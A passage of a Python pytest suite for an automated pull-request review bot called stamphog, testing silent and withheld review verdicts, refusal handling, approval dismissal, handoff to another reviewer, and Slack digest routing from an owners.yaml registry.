    head_sha = "sha160a"
    recorder.register_pr(REPO, 160, _silent_review_pr(160, head_sha, changed_files=len(files)), files)
    recorder.pr_reviews[(REPO, 160)] = [
        {"id": 7171, "state": "APPROVED", "commit_id": "sha-old", "user": {"login": "stamphog[bot]", "type": "Bot"}}
    ]
    sandbox = fakes.make_fake_sandbox_class(
        _refused_engine_output() if engine_output == "refused" else fakes.approved_engine_output()
    )
    capture_fn = MagicMock()

    with (
        override_settings(STAMPHOG_GITHUB_APP_SLUG="stamphog"),
        patch.object(activities, "get_sandbox_class_for_backend", lambda backend: sandbox),
        patch.object(activities, "summarize_refusal") as summarize,
        patch.object(activities, "ph_background_capture", return_value=capture_fn),
        patch(ROUTING_AFTER_VERDICT_DELAY) as routing_delay,
    ):
        silent_review_after_clean_external_review(team_id=team.id, repository=REPO, pr_number=160, head_sha=head_sha)

    run = ReviewRun.objects.for_team(team.id).get(pull_request__pr_number=160)
    assert (run.status, run.verdict) == (expect_status, expect_verdict)
    approved = expect_verdict == ReviewVerdict.APPROVED
    assert run.verdict_withheld is not approved
    assert (run.verdict_posted_at is not None) is approved
    summarize.assert_not_called()
    # FALLBACK routing hears every outcome, withheld ones included, because the head waits for this run.
    assert routing_delay.call_args.kwargs["outcome"] == (
        "gated" if expect_status == ReviewRunStatus.GATED else expect_verdict.value
    )
    # Dismissing a review also hides it as outdated, so both belong to the sweep.
    writes = [w["kind"] for w in recorder.github_writes if w["kind"] not in ("dismiss_review", "minimize_review")]
    assert writes == (["approve_review"] if approved else [])
    assert [w["review_id"] for w in recorder.github_writes if w["kind"] == "dismiss_review"] == [7171]
    assert _external_review_requests(handoff) == []
    (timings_call,) = [c for c in capture_fn.call_args_list if c.kwargs["event"] == "stamphog_review_timings"]
    assert timings_call.kwargs["properties"]["stamphog_review_trigger"] == "reviewhog_clean"
    assert timings_call.kwargs["properties"]["stamphog_verdict_published"] is approved


@pytest.mark.parametrize(
    "pr_overrides, author_permission, switch_on, enabled, live_head, prior_run, expect_new_run",
    [
        pytest.param({}, "write", True, True, "sha161a", False, True, id="queues-past-label-mode"),
        pytest.param({}, "write", False, True, "sha161a", False, False, id="switch-off"),
        pytest.param({}, "write", True, False, "sha161a", False, False, id="repo-disabled"),
        pytest.param({}, "write", True, True, "sha161b", False, False, id="head-moved"),
        pytest.param({"state": "closed"}, "write", True, True, "sha161a", False, False, id="closed"),
        pytest.param({"draft": True}, "write", True, True, "sha161a", False, False, id="draft"),
        pytest.param(
            {"user": {"login": "renovate[bot]", "type": "Bot"}}, "write", True, True, "sha161a", False, False, id="bot"
        ),
        pytest.param({"author_association": "NONE"}, "write", True, True, "sha161a", False, False, id="untrusted"),
        pytest.param({}, "read", True, True, "sha161a", False, False, id="author-below-write"),
        pytest.param({}, "write", True, True, "sha161a", True, False, id="head-already-reviewed"),
    ],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_silent_review_is_refused_by_every_gate_but_the_review_mode(
    team,
    stamphog_chain: StamphogChain,
    pr_overrides: dict,
    author_permission: str,
    switch_on: bool,
    enabled: bool,
    live_head: str,
    prior_run: bool,
    expect_new_run: bool,
) -> None:
    repo_config = _silent_repo_config(team.id)
    repo_config.review_on_clean_external_review = switch_on
    repo_config.enabled = enabled
    repo_config.save()
    recorder = stamphog_chain.recorder
    recorder.register_pr(REPO, 161, _silent_review_pr(161, live_head, **pr_overrides), _pr_files())
    recorder.collaborator_permissions[(REPO, "devex-dev")] = author_permission
    existing_ids = []
    if prior_run:
        pull_request = PullRequest.objects.for_team(team.id).create(
            team_id=team.id, repo_config=repo_config, pr_number=161, author_login="devex-dev"
        )
        existing_ids.append(
            ReviewRun.objects.for_team(team.id)
            .create(
                team_id=team.id,
                pull_request=pull_request,
                head_sha="sha161a",
                status=ReviewRunStatus.COMPLETED,
                verdict=ReviewVerdict.REFUSED,
            )
            .id
        )

    with (
        patch("products.stamphog.backend.tasks.tasks.execute_stamphog_review_workflow") as start,
        patch("products.stamphog.backend.tasks.tasks.route_reviewers_after_external_review.delay") as route,
    ):
        silent_review_after_clean_external_review(team_id=team.id, repository=REPO, pr_number=161, head_sha="sha161a")

    new_runs = list(ReviewRun.objects.for_team(team.id).exclude(id__in=existing_ids))
    assert len(new_runs) == int(expect_new_run)
    assert start.called is expect_new_run
    # A gate refusal gives no verdict, so a FALLBACK head that waits for this review must route without one.
    # A head that has a review, a switch that is off, and a disabled repo leave routing to its usual triggers.
    refused_by_a_gate = switch_on and enabled and not prior_run and not expect_new_run
    assert route.called is refused_by_a_gate
    if expect_new_run:
        assert new_runs[0].output == {"review_trigger": "reviewhog_clean"}
    assert recorder.github_writes == []


def _withheld_silent_refusal(team_id: int, recorder: fakes.GitHubRecorder, number: int, head_sha: str) -> ReviewRun:
    recorder.register_pr(REPO, number, _silent_review_pr(number, head_sha), _pr_files())
    recorder.review_threads[(REPO, number)] = [
        fakes.review_thread_node(path="src/util.py", comments=[("maintainer", "Please add a test for the empty case.")])
    ]
    sandbox = fakes.make_fake_sandbox_class(_refused_engine_output())
    with patch.object(activities, "get_sandbox_class_for_backend", lambda backend: sandbox):
        silent_review_after_clean_external_review(team_id=team_id, repository=REPO, pr_number=number, head_sha=head_sha)
    run = ReviewRun.objects.for_team(team_id).get(pull_request__pr_number=number)
    assert run.verdict_withheld
    return run


def _labeled_event(number: int, head_sha: str, base_sha: str) -> dict:
    event = fakes.build_pull_request_event(
        action="labeled",
        installation_id=INSTALLATION_ID,
        repo=REPO,
        number=number,
        title=f"PR {number}",
        body="Adds a small helper and a test.",
        author_login="devex-dev",
        head_sha=head_sha,
        head_ref=f"feat/pr-{number}",
        base_sha=base_sha,
    )
    event["pull_request"]["labels"] = [{"name": "stamphog"}]
    event["label"] = {"name": "stamphog"}
    return event


@pytest.mark.parametrize(
    "request_kind, change",
    [
        pytest.param("label", None, id="label-unchanged-publishes"),
        pytest.param("manual", None, id="manual-unchanged-publishes"),
        pytest.param("label", "new_comment", id="label-new-comment-reviews"),
        pytest.param("manual", "resolved_thread", id="manual-resolved-thread-reviews"),
        pytest.param("label", "moved_base", id="label-moved-base-reviews"),
        pytest.param("manual", "migration_check", id="manual-migration-check-reviews"),
    ],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_visible_request_publishes_a_withheld_verdict_only_while_its_inputs_hold(
    team, stamphog_chain: StamphogChain, request_kind: str, change: str | None
) -> None:
    _silent_repo_config(team.id)
    recorder = stamphog_chain.recorder
    head_sha = "sha162a"
    silent_run = _withheld_silent_refusal(team.id, recorder, 162, head_sha)
    pr = recorder.prs[(REPO, 162)]
    pr["labels"] = [{"name": "stamphog"}] if request_kind == "label" else []
    pr["updated_at"] = "2026-11-09T12:00:00Z"
    base_sha = BASE_SHA
    if change == "new_comment":
        recorder.issue_comments[(REPO, 162)] = [
            {"id": 1, "user": {"login": "maintainer"}, "author_association": "MEMBER", "body": "Please hold."}
        ]
    elif change == "resolved_thread":
        recorder.review_threads[(REPO, 162)] = [
            fakes.review_thread_node(
                path="src/util.py",
                comments=[("maintainer", "Please add a test for the empty case.")],
                is_resolved=True,
            )
        ]
    elif change == "moved_base":
        base_sha = "base001"
        pr["base"] = {**pr["base"], "sha": base_sha}
    sandbox = fakes.make_fake_sandbox_class(_refused_engine_output())
    capture_fn = MagicMock()
    check_runs = (
        [{"name": "Migration risk", "status": "completed", "conclusion": "success"}]
        if change == "migration_check"
        else []
    )

    with (
        patch.object(activities, "get_sandbox_class_for_backend", lambda backend: sandbox),
        patch.object(StamphogGitHubClient, "get_check_runs", return_value=check_runs),
        patch.object(activities, "ph_background_capture", return_value=capture_fn),
    ):
        if request_kind == "label":
            event = _labeled_event(162, head_sha, base_sha)
            assert stamphog_chain.post_webhook(event, delivery_id=str(uuid.uuid4())) == 202
        else:
            assert request_manual_review(team.id, None, REPO, 162).created is True

    silent_run.refresh_from_db()
    runs = list(ReviewRun.objects.for_team(team.id).filter(pull_request__pr_number=162).order_by("created_at"))
    assert len(runs) == 2
    visible_run = runs[1]
    assert visible_run.output["review_trigger"] == request_kind
    assert (visible_run.status, visible_run.verdict) == (ReviewRunStatus.COMPLETED, ReviewVerdict.REFUSED)
    assert visible_run.verdict_posted_at is not None
    comment_reviews = [w for w in recorder.github_writes if w["kind"] == "comment_review"]
    assert len(comment_reviews) == 1
    assert [w["label"] for w in recorder.github_writes if w["kind"] == "remove_label"] == ["stamphog"]
    timings = next(c for c in capture_fn.call_args_list if c.kwargs["event"] == "stamphog_review_timings")
    reused = change is None
    assert timings.kwargs["properties"]["stamphog_verdict_reused"] is reused
    assert len(sandbox.created_configs) == (0 if reused else 1)
    if reused:
        assert visible_run.output["reused_from_run_id"] == str(silent_run.id)
        assert not silent_run.verdict_withheld
        assert silent_run.verdict_posted_at == visible_run.verdict_posted_at
        assert comment_reviews[0]["body"]["body"].startswith("**Not approved")
        return
    assert visible_run.output["reused_from_run_id"] is None
    assert visible_run.output["withheld_verdict_outcome"] in ("inputs_changed", "base_moved")
    assert silent_run.verdict_withheld


@pytest.mark.parametrize(
    "stored_verdict",
    [
        pytest.param(ReviewVerdict.APPROVED, id="stored-approval-never-reposted"),
        pytest.param(ReviewVerdict.WAIT, id="stored-wait-never-reused"),
    ],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_withheld_approval_or_wait_is_never_reused(
    team, stamphog_chain: StamphogChain, stored_verdict: ReviewVerdict
) -> None:
    repo_config = _silent_repo_config(team.id)
    stamphog_chain.recorder.register_pr(REPO, 163, _silent_review_pr(163, "sha163a"), _pr_files())
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=163, author_login="devex-dev"
    )
    approved = stored_verdict == ReviewVerdict.APPROVED
    silent_run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha="sha163a",
        status=ReviewRunStatus.COMPLETED,
        verdict=stored_verdict,
        output={
            "review_trigger": "reviewhog_clean",
            "pr": {"base": {"ref": "master", "sha": BASE_SHA}},
            "reviewer_raw": fakes.approved_engine_output() if approved else _waiting_engine_output(),
            "decision_fingerprint": "x",
        },
    )

    with patch("products.stamphog.backend.tasks.tasks.execute_stamphog_review_workflow"):
        queued = request_manual_review(team.id, None, REPO, 163)

    assert queued.created is True
    assert "withheld_run_id" not in queued.run.output
    if not approved:
        return
    # The adopt step refuses a stored approval on its own too, whatever pointed the run at it. An
    # earlier attempt that adopted the verdict left reused_from_run_id behind, and the refusal clears it.
    ReviewRun.objects.for_team(team.id).filter(id=queued.run.id).update(
        output={**queued.run.output, "withheld_run_id": str(silent_run.id), "reused_from_run_id": str(silent_run.id)}
    )
    result = _run_activity(reuse_withheld_verdict, StamphogReviewInput(str(queued.run.id), team.id))
    assert result == {"reused": False}
    queued.run.refresh_from_db()
    assert queued.run.output["withheld_verdict_outcome"] == "approval"
    assert queued.run.output["reused_from_run_id"] is None
    assert stamphog_chain.recorder.github_writes == []


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_mark_review_failed_dismisses_an_orphaned_approval(team, stamphog_chain: StamphogChain) -> None:
    # post_verdict can approve on GitHub, persist the id, and then exhaust retries before the
    # terminal save — the workflow's failure path is the last chance to retract that approval:
    # without a future delivery, nothing else ever sweeps a FAILED run's orphan. It's also the last
    # chance to remove the "review in flight" 👀 signal_review_started posted for this same run.
    repo_config = _repo_config(team.id)
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=119, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha="sha119a",
        status=ReviewRunStatus.REVIEWING,
        posted_review_id=888,
        output={"own_eyes_reaction_id": 777},
    )

    with patch("products.stamphog.backend.temporal.activities.ph_scoped_capture") as mock_capture_cm:
        mock_capture_cm.return_value.__enter__.return_value = MagicMock()
        mock_capture_cm.return_value.__exit__.return_value = False
        _run_activity(mark_review_failed, MarkReviewFailedInput(str(run.id), team.id, "terminal save kept failing"))

    dismissals = [w for w in stamphog_chain.recorder.github_writes if w["kind"] == "dismiss_review"]
    assert [d["review_id"] for d in dismissals] == [888]
    removals = [w for w in stamphog_chain.recorder.github_writes if w["kind"] == "remove_reaction"]
    assert [r["reaction_id"] for r in removals] == [777]
    run.refresh_from_db()
    assert run.status == ReviewRunStatus.FAILED
    assert run.approval_dismissed_at is not None


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_mark_review_failed_never_rewrites_a_terminal_run(team) -> None:
    # post_verdict saves COMPLETED (approval already posted to GitHub) before its trailing digest
    # stamp; a failure in that tail must not rewrite the delivered outcome to FAILED.
    repo_config = _repo_config(team.id)
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=102, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha="sha-y",
        status=ReviewRunStatus.COMPLETED,
        verdict=ReviewVerdict.APPROVED,
    )

    with patch("products.stamphog.backend.temporal.activities.ph_scoped_capture"):
        _run_activity(mark_review_failed, MarkReviewFailedInput(str(run.id), team.id, "late digest stamp blew up"))

    run.refresh_from_db()
    assert run.status == ReviewRunStatus.COMPLETED
    assert run.verdict == ReviewVerdict.APPROVED
    assert not run.error


def _waiting_engine_output() -> str:
    payload = {
        "final_verdict": "WAIT",
        "reviewer": {"reasoning": "PostHog Review is still reviewing this commit.", "issues": []},
        "gates": [{"name": "size", "passed": True}],
        "review_body": "Waiting for PostHog Review.",
    }
    return json.dumps(payload)


def _refused_engine_output() -> str:
    payload = {
        "final_verdict": "REFUSED",
        "reviewer": {"reasoning": "Touches risky territory without assurance.", "issues": ["billing change"]},
        "gates": [{"name": "size", "passed": True}],
        "review_body": "Refused by stamphog.",
    }
    return json.dumps(payload)


@pytest.mark.parametrize(
    "review_mode,next_review",
    [
        (ReviewMode.LABEL, "Push a fix to get another review. That review only shows up here if it approves."),
        (ReviewMode.ALL, "Push a fix to get another review. To have this commit"),
    ],
    ids=["label_mode", "all_mode"],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_refused_verdict_strips_trigger_label(
    team, stamphog_chain: StamphogChain, handoff: MagicMock, review_mode: ReviewMode, next_review: str
) -> None:
    # A refusal removes the trigger label in both modes, so the author requests the next review by adding it.
    repo_config = _repo_config(team.id)
    repo_config.review_mode = review_mode
    repo_config.save()
    head_sha = "sha-refused"
    stamphog_chain.recorder.register_pr(REPO, 101, _pr_object(101, "devex-dev", head_sha))
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=101, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha=head_sha,
        status=ReviewRunStatus.REVIEWING,
        output={"reviewer_raw": _refused_engine_output()},
    )

    _run_activity(post_verdict, StamphogReviewInput(review_run_id=str(run.id), team_id=team.id))

    run.refresh_from_db()
    assert run.verdict == ReviewVerdict.REFUSED
    writes = stamphog_chain.recorder.github_writes
    label_removals = [w for w in writes if w["kind"] == "remove_label"]
    assert label_removals == [{"kind": "remove_label", "repo": REPO, "number": 101, "label": "stamphog"}]
    (review,) = [w for w in writes if w["kind"] == "comment_review"]
    assert next_review in review["body"]["body"]

    # Neither mode hands off to ReviewHog: this PR has a human author who reads the refusal, so a
    # second unrequested bot review is not stamphog's call to make. Only self-driving runs hand off
    # (test_refused_verdict_hands_off_to_reviewhog_only_when_self_driving).
    assert _external_review_requests(handoff) == []


@pytest.mark.parametrize(
    "review_mode,inbox_review,expect_handoff,expect_strip",
    [
        (ReviewMode.ALL, {"trigger": "inbox"}, True, False),
        (ReviewMode.LABEL, {"trigger": "inbox"}, True, True),
        (ReviewMode.ALL, None, False, True),
        (ReviewMode.LABEL, None, False, True),
    ],
    ids=[
        "self_driving_in_all_mode_hands_off",
        "self_driving_in_label_mode_hands_off",
        "human_pr_in_all_mode_does_not",
        "human_pr_in_label_mode_does_not",
    ],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_refused_verdict_hands_off_to_reviewhog_only_when_self_driving(
    team,
    stamphog_chain: StamphogChain,
    handoff: MagicMock,
    review_mode: ReviewMode,
    inbox_review: dict | None,
    expect_handoff: bool,
    expect_strip: bool,
) -> None:
    # A self-driving PR has no author to read the refusal, so ReviewHog's deeper review is the next
    # step; a human PR's author decides that for themselves. Inbox provenance outranks the repo's
    # review mode both ways, which is why the mode is crossed with it here: an ALL-mode repo must
    # still hand off its self-driving PRs, and must not hand off the human ones it reviews by default.
    repo_config = _repo_config(team.id)
    repo_config.review_mode = review_mode
    repo_config.save()
    head_sha = "sha-refused-handoff-trigger"
    stamphog_chain.recorder.register_pr(REPO, 101, _pr_object(101, "devex-dev", head_sha))
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=101, author_login="devex-dev"
    )
    output: dict = {"reviewer_raw": _refused_engine_output()}
    if inbox_review is not None:
        output["inbox_review"] = inbox_review
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha=head_sha,
        status=ReviewRunStatus.REVIEWING,
        output=output,
    )

    _run_activity(post_verdict, StamphogReviewInput(review_run_id=str(run.id), team_id=team.id))

    run.refresh_from_db()
    assert run.verdict == ReviewVerdict.REFUSED
    requests = [(r.repository, r.pr_number, r.head_sha) for r in _external_review_requests(handoff)]
    assert requests == ([(REPO, 101, head_sha)] if expect_handoff else [])
    assert bool([w for w in stamphog_chain.recorder.github_writes if w["kind"] == "remove_label"]) is expect_strip


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_refused_verdict_lands_even_when_reviewhog_handoff_fails(
    team, stamphog_chain: StamphogChain, handoff: MagicMock
) -> None:
    # The ReviewHog handoff is a secondary, cross-product notification that runs AFTER the durable
    # terminal save, so the refusal itself is never at risk. Left uncaught, though, the hook's exception
    # would fail the activity and trigger a retry, re-running already-succeeded side effects (posting
    # the sticky comment, stripping the trigger label). The run carries inbox provenance because only a
    # self-driving refusal reaches the handoff.
    repo_config = _repo_config(team.id)
    head_sha = "sha-refused-handoff"
    stamphog_chain.recorder.register_pr(REPO, 101, _pr_object(101, "devex-dev", head_sha))
    handoff.side_effect = RuntimeError("handoff failure")
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=101, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha=head_sha,
        status=ReviewRunStatus.REVIEWING,
        output={"reviewer_raw": _refused_engine_output(), "inbox_review": {"trigger": "inbox"}},
    )

    _run_activity(post_verdict, StamphogReviewInput(review_run_id=str(run.id), team_id=team.id))

    run.refresh_from_db()
    assert run.status == ReviewRunStatus.COMPLETED
    assert run.verdict == ReviewVerdict.REFUSED


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_superseded_refusal_does_not_hand_off_to_reviewhog(
    team, stamphog_chain: StamphogChain, handoff: MagicMock
) -> None:
    # The ReviewHog handoff runs AFTER the conditional terminal save, so a refusal that loses the save
    # to a supersession (a synchronize/re-review delivery landing between the head guard and the save)
    # must not trigger ReviewHog for the stale refusal — a newer run may approve the same head. The run
    # returns skipped_superseded and the handoff never runs. The run carries inbox
    # provenance so the supersession is what blocks the handoff, not the self-driving-only condition.
    repo_config = _repo_config(team.id)
    head_sha = "sha-refused-superseded"
    stamphog_chain.recorder.register_pr(REPO, 101, _pr_object(101, "devex-dev", head_sha))
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=101, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha=head_sha,
        status=ReviewRunStatus.REVIEWING,
        output={"reviewer_raw": _refused_engine_output(), "inbox_review": {"trigger": "inbox"}},
    )
    # A concurrent delivery flips the run to SUPERSEDED during the non-approval review post (before the
    # terminal save), so the conditional .exclude(status=SUPERSEDED).update(...) matches nothing and the
    # run returns skipped_superseded. This reaches the terminal-save early return, NOT the top guard —
    # the run is REVIEWING at load.
    original_post_review = activities._post_non_approval_review

    def _supersede_then_post(client, repo, posting_run, pr, body) -> None:
        ReviewRun.objects.for_team(team.id).filter(id=run.id).update(status=ReviewRunStatus.SUPERSEDED)
        original_post_review(client, repo, posting_run, pr, body)

    with patch.object(activities, "_post_non_approval_review", side_effect=_supersede_then_post):
        result = _run_activity(post_verdict, StamphogReviewInput(review_run_id=str(run.id), team_id=team.id))

    assert result == {"verdict": "skipped_superseded"}
    handoff.assert_not_called()


@pytest.mark.parametrize(
    "approved_at_sha,expected_audience_key",
    [
        ("sha-merged", "team-devex"),
        (None, ""),
        ("sha-earlier", ""),
    ],
    ids=["approved_at_merged_head", "never_approved", "approved_at_earlier_head"],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_merged_pr_digest_eligibility_gate(
    team,
    stamphog_chain: StamphogChain,
    approved_at_sha: str | None,
    expected_audience_key: str,
) -> None:
    # Regression guard: the approved-head_sha eligibility gate. Merge facts are always recorded,
    # but audiences are stamped only when a stamphog-approved run exists at the exact merged head
    # SHA — that run is also where the ownership the audience is built from comes from.
    repo_config = _repo_config(team.id)
    author, merged_head = "devex-dev", "sha-merged"
    _make_pr_with_review(team.id, repo_config, number=101, author=author, approved_at_sha=approved_at_sha)

    status = stamphog_chain.post_webhook(_merged_event(101, author, merged_head), delivery_id=str(uuid.uuid4()))
    assert status == 202

    pr = PullRequest.objects.for_team(team.id).get(repo_config=repo_config, pr_number=101)
    assert pr.merged_at is not None
    assert pr.merge_commit_sha == "merge101"
    assert _audience_keys(team.id, pr) == ([expected_audience_key] if expected_audience_key else [])


def _audience_keys(team_id: int, pull_request: PullRequest) -> list[str]:
    return sorted(
        PullRequestAudience.objects.for_team(team_id)
        .filter(pull_request=pull_request)
        .values_list("audience_key", flat=True)
    )


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_unreadable_owners_registry_posts_nothing(team, stamphog_chain: StamphogChain) -> None:
    # Routing is derived every run and never cached, so a fetch failure does not read as "this team
    # has no entry" — it silently reroutes. The unreadable repo could be the one every other repo
    # inherits from, so the whole team's run stops and the merges wait for tomorrow. A repo that is
    # permanently broken gets switched off, which drops it from the candidate list.
    repo_config = _repo_config(team.id)
    Integration.objects.create(
        team_id=team.id, kind="slack", config={"authed_user": {"id": "U1"}}, sensitive_config={"access_token": "x"}
    )
    pr = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=101, author_login="apm-dev", merged_at=timezone.now()
    )
    PullRequestAudience.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pr, audience_key="logs", reason=AudienceReason.OWNED
    )
    fakes.FakeSlackIntegration.reset(channels=[{"id": "C-LOGS", "name": "logs"}])

    with patch(
        "products.stamphog.backend.logic.channel_resolution.StamphogGitHubClient",
        side_effect=RuntimeError("github down"),
    ):
        send_daily_digests()

    assert not DigestRun.objects.for_team(team.id).exists()
    assert fakes.FakeSlackIntegration.posted_messages == []


# owners_yaml validates the whole document, so the registry has to arrive inside a real one.
_OWNERS_YAML_HEAD = "version: 1\nowners: []\n"


@pytest.mark.parametrize(
    "registry_yaml,workspace_channels,expected",
    [
        (
            _OWNERS_YAML_HEAD + "teams:\n  logs:\n    slack: '#team-apm'\n",
            [{"id": "C-APM", "name": "team-apm"}],
            ("C-APM", True, ChannelResolutionSource.OWNERS_CONTACT),
        ),
        (_OWNERS_YAML_HEAD + "teams:\n  logs:\n    slack: false\n", [{"id": "C-LOGS", "name": "logs"}], None),
        (
            _OWNERS_YAML_HEAD + "teams:\n  other-team:\n    slack: '#elsewhere'\n",
            [{"id": "C-LOGS", "name": "logs"}],
            ("C-LOGS", True, ChannelResolutionSource.SLACK_NAME_MATCH),
        ),
        (_OWNERS_YAML_HEAD + "teams:\n  logs:\n    slack: '#team-apm'\n", [{"id": "C-LOGS", "name": "logs"}], None),
    ],
    ids=[
        "declared_channel_provisions_enabled",
        "declared_no_channel_stops",
        "no_entry_falls_through_to_name_match",
        "declared_channel_missing_never_falls_back_to_the_slug",
    ],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_owners_registry_routes_a_team_whose_channel_is_not_its_slug(
    team, stamphog_chain: StamphogChain, registry_yaml: str, workspace_channels: list, expected: tuple | None
) -> None:
    # The derived "#<slug>" is wrong for the teams whose channel was named before the slug existed
    # ("logs" posts to #team-apm), which is exactly what the owners.yaml registry records. Two of
    # these guard deliberate dead ends: `slack: false` is an answer, not a gap, and a declared
    # channel that is missing must never retry the slug — the slug is the name it was correcting.
    repo_config = _repo_config(team.id)
    Integration.objects.create(
        team_id=team.id, kind="slack", config={"authed_user": {"id": "U1"}}, sensitive_config={"access_token": "x"}
    )
    stamphog_chain.recorder.policy_files["owners.yaml"] = registry_yaml
    pr = PullRequest.objects.for_team(team.id).create(
        team_id=team.id,
        repo_config=repo_config,
        pr_number=101,
        title="Tune the log ingestion batch size",
        author_login="apm-dev",
        pr_url=f"https://github.com/{REPO}/pull/101",
        merged_at=timezone.now(),
    )
    PullRequestAudience.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pr, audience_key="logs", reason=AudienceReason.OWNED
    )
    fakes.FakeSlackIntegration.reset(channels=workspace_channels)

    send_daily_digests()

    runs = list(DigestRun.objects.for_team(team.id).filter(audience_key="logs"))
    if expected is None:
        assert runs == []
        assert PullRequestAudience.objects.for_team(team.id).get(audience_key="logs").digest_run_id is None
        return
    channel_id, _, source = expected
    assert [(r.slack_channel_id, r.resolution_source) for r in runs] == [(channel_id, source)]


def _merged_pr_with_audience(
    team_id: int, repo_config: StamphogRepoConfig, *, number: int, audience_key: str
) -> PullRequest:
    pr = PullRequest.objects.for_team(team_id).create(
        team_id=team_id,
        repo_config=repo_config,
        pr_number=number,
        title="Bump the deployment image tag",
        author_login="devex-dev",
        pr_url=f"https://github.com/{repo_config.repository}/pull/{number}",
        merged_at=timezone.now(),
    )
    PullRequestAudience.objects.for_team(team_id).create(
        team_id=team_id, pull_request=pr, audience_key=audience_key, reason=AudienceReason.AUTHORED
    )
    return pr


_STANDUP_REGISTRY = _OWNERS_YAML_HEAD + "teams:\n  team-devex:\n    slack: '#team-devex-standup'\n"
_DEVEX_WORKSPACE = [
    {"id": "C-STANDUP", "name": "team-devex-standup"},
    {"id": "C-DEVEX", "name": "team-devex"},
]


@pytest.mark.parametrize("registry_repo_digest_enabled", [True, False])
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_registry_of_one_connected_repo_routes_an_audience_from_a_repo_without_one(
    team, stamphog_chain: StamphogChain, registry_repo_digest_enabled: bool
) -> None:
    # A deployment repo carries no ownership metadata, so its merges resolve to the author's team
    # slug and nothing else. Reading only the repo the merge came from would name-match that slug
    # and bind the team to a disabled #team-devex, even though a repo it also connected declares
    # the real channel. Every repo the team still uses is a candidate registry, so the declaration
    # wins — including from a repo whose own digests are off, since the registry is ownership
    # metadata rather than digest configuration.
    _repo_config(team.id, repository="acme/charts")
    _repo_config(team.id, repository="acme/widgets", digest_enabled=registry_repo_digest_enabled)
    Integration.objects.create(
        team_id=team.id, kind="slack", config={"authed_user": {"id": "U1"}}, sensitive_config={"access_token": "x"}
    )
    stamphog_chain.recorder.repo_files[("acme/widgets", "owners.yaml")] = _STANDUP_REGISTRY
    _merged_pr_with_audience(
        team.id,
        StamphogRepoConfig.objects.for_team(team.id).get(repository="acme/charts"),
        number=101,
        audience_key="team-devex",
    )
    fakes.FakeSlackIntegration.reset(channels=_DEVEX_WORKSPACE)

    send_daily_digests()

    run = DigestRun.objects.for_team(team.id).get(audience_key="team-devex")
    assert (run.slack_channel_id, run.resolution_source) == ("C-STANDUP", ChannelResolutionSource.OWNERS_CONTACT)


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_repository_with_no_commits_does_not_block_the_teams_other_digests(
    team, stamphog_chain: StamphogChain
) -> None:
    # A repository with no commits has no default branch, so its head lookup answers with a null.
    # Treating that as an unreadable routing file took the whole team's run down, which meant one
    # freshly connected repo silenced every other repo's morning digest.
    _repo_config(team.id, repository="acme/charts")
    _repo_config(team.id, repository="acme/widgets")
    Integration.objects.create(
        team_id=team.id, kind="slack", config={"authed_user": {"id": "U1"}}, sensitive_config={"access_token": "x"}
    )
    stamphog_chain.recorder.empty_repositories.add("acme/charts")
    stamphog_chain.recorder.repo_files[("acme/widgets", "owners.yaml")] = _STANDUP_REGISTRY
    _merged_pr_with_audience(
        team.id,
        StamphogRepoConfig.objects.for_team(team.id).get(repository="acme/widgets"),
        number=101,
        audience_key="team-devex",
    )
    fakes.FakeSlackIntegration.reset(channels=_DEVEX_WORKSPACE)

    send_daily_digests()

    assert DigestRun.objects.for_team(team.id).get(audience_key="team-devex").slack_channel_id == "C-STANDUP"


@pytest.mark.parametrize(
    "audience_repository,expected_channel",
    [("acme/aardvark", "C-STANDUP"), ("acme/widgets", "C-DEVEX")],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_each_repos_registry_answers_for_its_own_merges(
    team, stamphog_chain: StamphogChain, audience_repository: str, expected_channel: str
) -> None:
    # Two repos naming different channels for one team is a scope, not a race. Each answers for the
    # merges that came from it, so neither declaration is discarded and no sort order decides. The
    # old behavior bound the team to one channel forever, whichever provisioned first.
    _repo_config(team.id, repository="acme/aardvark")
    _repo_config(team.id, repository="acme/widgets")
    Integration.objects.create(
